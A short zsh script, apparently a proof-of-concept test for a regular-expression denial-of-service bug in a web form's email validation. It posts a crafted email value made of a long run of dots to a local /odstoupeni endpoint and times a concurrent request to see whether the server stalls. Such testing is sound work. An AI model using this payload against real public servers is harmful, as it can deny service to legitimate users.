#!/bin/zsh
# usage: roo1.sh <port> <dots>
PORT=$1; N=$2
DOTS=$(printf '.%.0s' $(seq 1 $N))
BODY="order_number=1&name=xx&email=a%40${DOTS}%40"
echo "body bytes: ${#BODY}"
START=$(perl -MTime::HiRes=time -e 'printf "%.3f", time')
curl -s -o post.out -w 'POST /odstoupeni status=%{http_code} time_total=%{time_total}s\n' -X POST http://127.0.0.1:$PORT/odstoupeni -H 'Content-Type: application/x-www-form-urlencoded' --data "$BODY" &
CP=$!
perl -MTime::HiRes=sleep -e 'sleep 0.3'
curl -s -o /dev/null -w 'concurrent GET / (sent 0.3s after the POST) status=%{http_code} time_total=%{time_total}s\n' http://127.0.0.1:$PORT/
wait $CP
grep -o 'Zadejte prosím platný e-mail\.' post.out | head -1
